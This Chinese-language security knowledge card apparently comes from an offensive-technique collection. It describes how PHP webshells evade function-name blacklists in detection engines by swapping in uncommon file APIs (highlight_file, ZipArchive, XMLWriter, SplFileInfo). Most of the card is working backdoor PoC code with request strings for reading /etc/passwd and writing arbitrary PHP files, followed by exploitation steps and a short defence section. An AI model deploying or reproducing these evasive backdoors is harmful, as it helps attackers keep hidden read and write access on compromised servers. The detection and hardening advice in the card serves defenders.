---
id: web-php-rce-uncommon-file-io-api-detection-evasion
title: PHP 免杀文件读写原语矩阵：用 highlight_file/ZipArchive/XMLWriter/SplFileInfo 等非常见类与函数替代 file_get_contents/fopen，绕过检测引擎函数黑名单
type: scenario
domain: web
path: web/php/rce
technique: uncommon-file-io-api-detection-evasion
aliases:
- 伏魔引擎绕过
- 任意文件读取免杀
- 任意文件写入免杀
- ZipArchive 任意文件写入
- ZipArchive 任意文件读取
- XMLWriter 写任意文件
- SplFileInfo 读文件
- highlight_file 读文件
- show_source 读文件
tags:
- php
- webshell
- evasion
- detection-bypass
- rasp
- file-read
- file-write
- ziparchive
- xmlwriter
- splfileinfo
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V776
  verified_at: '2026-11-14T19:03:26+08:00'
  notes: 已对照原文全文核对（该文 images=0，无截图可对照）：highlight_file/show_source、ZipArchive 读写、XMLWriter openUri/writeRaw、SplFileInfo 逐行读取的代码与参数与原文一致；filter_input_array(2-1)=INPUT_GET 的归一化已在卡内注明。修正：原文 ZipArchive 读取 PoC 的 open 判断为笔误（open 成功反而 exit），卡内改为 CREATE|OVERWRITE 并加注。伏魔引擎绕过效果原文无任何检测判定截图/回显，属未验证点，confidence 维持 medium 并已在卡尾注明仅对函数名匹配型引擎成立。dedup top 候选均为不同链（/dev/fd 描述符读、php://filter 链、phar/反序列化 sink、zip 上传解压等），不构成重复。frontmatter 无 sources/source_url；未本机复跑 PoC。
---

## 一句话结论

当 RASP/WebShell 检测引擎主要按函数名黑名单（`file_get_contents`、`fopen`、`fread`、`file_put_contents`、`fwrite` 等）识别「任意文件读写后门」时，改用语义等价但不在名单里的 PHP 类/方法即可完成同样的读写：读文件用 `highlight_file`/`show_source`、`SplFileInfo::openFile`、`ZipArchive::addFile`+`getFromName`；写文件用 `ZipArchive::addFromString`+`extractTo`（先写进压缩包再解压到任意目录）、`XMLWriter::openUri`+`writeRaw`。

## 原理

- 检测引擎（如阿里云伏魔这类面向 PHP 后门的引擎）判断「多功能后门」时，强依赖对常见文件 I/O 函数调用的匹配：`file_get_contents`、`fopen`/`fread`/`fclose`、`file_put_contents`、`fwrite`、`readfile` 等。它们大多是对函数名字面量做规则/权重匹配（规则或模型特征），而不是跟踪底层文件系统行为。
- 同一类文件操作在 PHP 里有大量语义等价的入口，且很多是「正常业务也会用」的类库方法，不在后门函数黑名单里：
  - `highlight_file($path)` / 别名 `show_source($path)`：本用于输出 PHP 源码高亮。它会打开并读取**任意**文件（不限于 PHP），把内容经过 HTML 转义后打印；对非 PHP 文件等价于带转义的 `file_get_contents`。文章用 `@` 抑制告警。
  - `ZipArchive::addFile($file, $localname)` 把目标文件读进压缩包，`getFromName($localname)` 取出原始字节 —— 读文件全程没有出现任何文件读取函数名。
  - `ZipArchive::addFromString($name, $content)` 把攻击者控制的 `$content` 以 `$name` 写进 zip 文件（zip 文件本身是普通可写文件），再 `extractTo($dir)` 解压到任意目录 —— 两步都是压缩库的合法功能，合起来构成「内容、文件名、目标目录三者全可控」的任意文件写入，可直接落 PHP 文件。
  - `XMLWriter::openUri($file)` 把输出目标设为任意本地路径，`writeRaw($content)` 原样写入文本 —— 一个「写 XML」的类被当成写任意文件用；`xmlwriter_open_uri`/`xmlwriter_write_raw` 过程式写法效果相同。
  - `SplFileInfo($file)->openFile("r")` 返回 `SplFileObject`，用 `fgets()`/`eof()` 逐行读出内容 —— 读文件能力藏在 SPL 类的迭代接口里。
- 之所以能绕过：这些调用在源码中既不是高危函数名，也不符合「一句话木马」的拼接/编码特征；静态规则对 `new ZipArchive`、`new XMLWriter` 这类对象化写法覆盖弱，而检测引擎又通常不做完整的文件系统调用链追踪。换句话说，绕过的是**检测特征**而不是文件系统语义 —— 操作最终还是落到同一套 `open/read/write` 系统调用上。
- 该思路的边界：对「在系统调用层/流包装层统一 hook 文件操作」的行为型 RASP、以及 `open_basedir` 限制目录的场景无效；只对函数名/模式匹配型检测有意义。

## 触发条件

- 攻击者已能在目标上执行任意 PHP（WebShell、上传点、RCE 或代码注入点），需要让后门在检测引擎视角下「看起来不像文件读写后门」。
- 目标 PHP 装有相应扩展：`zip`（ZipArchive）、`xmlwriter`（XMLWriter）、SPL（默认内置）；`highlight_file` 为核心函数无需扩展。
- 进程对目标文件/目录有读或写权限；写场景需要 `tmpzip` 与 `filePath` 指向可写路径。
- 检测引擎以函数名黑名单/静态特征为主，且未对非常见文件 API 建立行为基线。

## 利用步骤

1. 确认执行环境与扩展：`php -m` 或 `function_exists('xmlwriter_open_uri')`、`class_exists('ZipArchive')`。
2. 读文件：优先 `highlight_file($path)`（无扩展依赖）；需要「干净字节」时用 `ZipArchive::addFile` + `getFromName` 或 `SplFileInfo::openFile`。
3. 写文件：`ZipArchive` 路线（内容、文件名、解压目录全可控，最通用）；`XMLWriter` 路线适合目标没有 zip 扩展时。
4. 用 GET/POST 参数把路径、内容参数化，做成小型后门，避免源码出现 `file_get_contents`/`fopen` 等关键字。
5. 验证：读取 `/etc/passwd` 或写入一个随机命名的文件后访问；确认回显/落盘成功。

## PoC

以下为文章给出的最小后门形态（`filter_input_array(1)` 即 `INPUT_GET`，原文用数字常量缩短代码）：

读文件 —— highlight_file / show_source：

```php
<?php
$tmp = filter_input_array(1);          // INPUT_GET
@highlight_file($tmp["file"]);
```

```php
<?php
$tmp = filter_input_array(1);
@show_source($tmp["file"]);            // highlight_file 的别名
```

请求：`?file=/etc/passwd`

读文件 —— ZipArchive 打包再取回：

```php
<?php
$tmp = filter_input_array(1);
$zipTmpPath = $tmp["tmpzip"];
$filename   = $tmp["file"];
$zip = new ZipArchive();
$zip->open($zipTmpPath, ZipArchive::CREATE | ZipArchive::OVERWRITE); // 补 CREATE：临时包不存在时才能新建（原文 open 判断疑似笔误，成功反而 exit）
$zip->addFile($filename, basename($filename));
$zip->close();
if ($zip->open($zipTmpPath) !== TRUE) { exit("cannot open\n"); }
echo $zip->getFromName(basename($filename));
$zip->close();
```

请求：`?tmpzip=/tmp/tgao.zip&file=/etc/passwd`（`tmpzip` 需可写）

写文件 —— ZipArchive 先打包再解压：

```php
<?php
$zip = new ZipArchive();
$tmp = filter_input_array(1);
$zipTmpPath = $tmp["tmpzip"];
if ($zip->open($zipTmpPath, ZipArchive::CREATE) !== TRUE) { exit("cannot open\n"); }
$zip->addFromString($tmp["filename"], $tmp["content"]);
$zip->close();
if ($zip->open($zipTmpPath) !== TRUE) { exit("cannot open\n"); }
$flag = $zip->extractTo($tmp["filePath"]);
echo $flag ? "success write: ".$tmp["filePath"]."/".$tmp["filename"] : "fail write";
$zip->close();
unlink($zipTmpPath);
```

请求：`?tmpzip=/tmp/test.zip&filename=tgao.php&content=%3C%3Fphp%20phpinfo()%3B&filePath=/tmp`

写文件 —— XMLWriter（对象式与过程式等价）：

```php
<?php
$tmp = filter_input_array(1);
$w = new XMLWriter();
$w->openUri($tmp["file"]);
$w->writeRaw($tmp["content"]);
```

```php
<?php
$tmp = filter_input_array(1);
$w = xmlwriter_open_uri($tmp["file"]);
xmlwriter_write_raw($w, $tmp["content"]);
```

请求：`?file=/tmp/test&content=hello`

读文件 —— SplFileInfo 逐行读取：

```php
<?php
$file = filter_input(1, "file");
$fileobj = (new SplFileInfo($file))->openFile("r");
while (!$fileobj->eof()) {
    echo $fileobj->fgets()."<br/>";
}
```

请求：`?file=/etc/passwd`

## 变体与关联

- 同类「不常见文件入口」还有：`DOMDocument::loadXML` + `xinclude()`（`xi:include parse="text" href="file:///..."`，见 [[web-generic-xxe-xinclude-file-read-hidden-surface]]）、`SimpleXMLElement`/`SimpleXMLIterator`/`simplexml_load_string(..., LIBXML_NOENT)` 构造 XXE 读文件（见 [[web-generic-xxe-inband-file-read-default-insecure]]）、`curl_init("file:///...")` 经 `curl_exec` 读文件（SSRF/file 协议类卡）。
- 函数名本身也能隐藏：用 `iconv_mime_decode` 从 MIME 编码字解码出 `fopen`/`fread`/`file` 等函数名再变量函数调用，源码不出现明文关键字（见 [[web-php-rce-iconv-mime-decode-function-name-obfuscation]]）。
- 与 [[web-php-rce-alternate-file-read-commands-error-oracle]] 的分工：那张卡是系统命令层面的 `cat` 替代；本卡是 PHP 用户态 API 层面的替代。
- 与 [[web-php-rce-webshell-callback-wrapper-variable-function-regex-bypass]] 等「调用形态免杀」卡互补：那些绕的是 `$f(...)` 结构正则，本卡绕的是文件函数名黑名单。
- 原文为伏魔挑战赛「多功能场景」测试，思路分三类：非常见类/方法、借漏洞读文件（XXE/SSRF/文件包含）、强制绕过常见函数；本卡收录第一类，第三类的 iconv 技巧另卡收录。

## 检测与防御

- 防御思路：不要依赖函数名黑名单。用行为型 RASP/内核层审计（inotify、eBPF、`open`/`write` 系统调用 hook）监控 Web 进程对敏感路径的读写；`open_basedir` 限定可访问目录；Web 目录禁止 PHP 进程写入；定期核对新增文件与压缩包落盘行为。
- 检测线索：上传/落盘内容中出现 `new ZipArchive`/`extractTo`/`openUri`/`writeRaw`/`highlight_file`/`show_source`/`SplFileInfo` 等非常见组合；Web 进程对 `/etc/passwd`、站点配置、其他站点目录的读取；`/tmp`、上传目录出现 zip 文件后立即解压。
- 加固：禁用不必要的 `zip`/`xmlwriter` 扩展；`disable_functions` 与 `open_basedir` 组合；只读挂载静态目录；对压缩包解压目标做目录白名单（应用层 normalize + 前缀校验）。
- 注意：本卡所述绕过针对「按函数名匹配」的检测引擎有效；对完整行为审计型防护无效，confidence 按原文挑战赛场景标 medium（原文未给出各样本的检测判定截图）。
